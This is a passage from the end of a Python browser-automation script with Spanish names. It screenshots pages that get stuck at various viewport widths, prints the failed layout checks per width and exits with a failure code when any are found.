                        await pagina.screenshot(path=str(SALIDA / f"ATASCO-{ancho}-{n}.png"), full_page=True)
                        print(f"\n[atasco en {ancho}px] {pagina.url}\n" + (await pagina.inner_text("body"))[:1500])
                raise
        await nav.close()
    for ancho, nombre, lista in fallos:
        print(f"\n[{ancho}px · {nombre}]")
        for f in lista[:12]:
            print("  -", f)
    print(f"\nVistas medidas: {vistas} · comprobaciones del recorrido: {comprobaciones} · con fallos: {len(fallos)}")
    sys.exit(1 if fallos else 0)

asyncio.run(main())
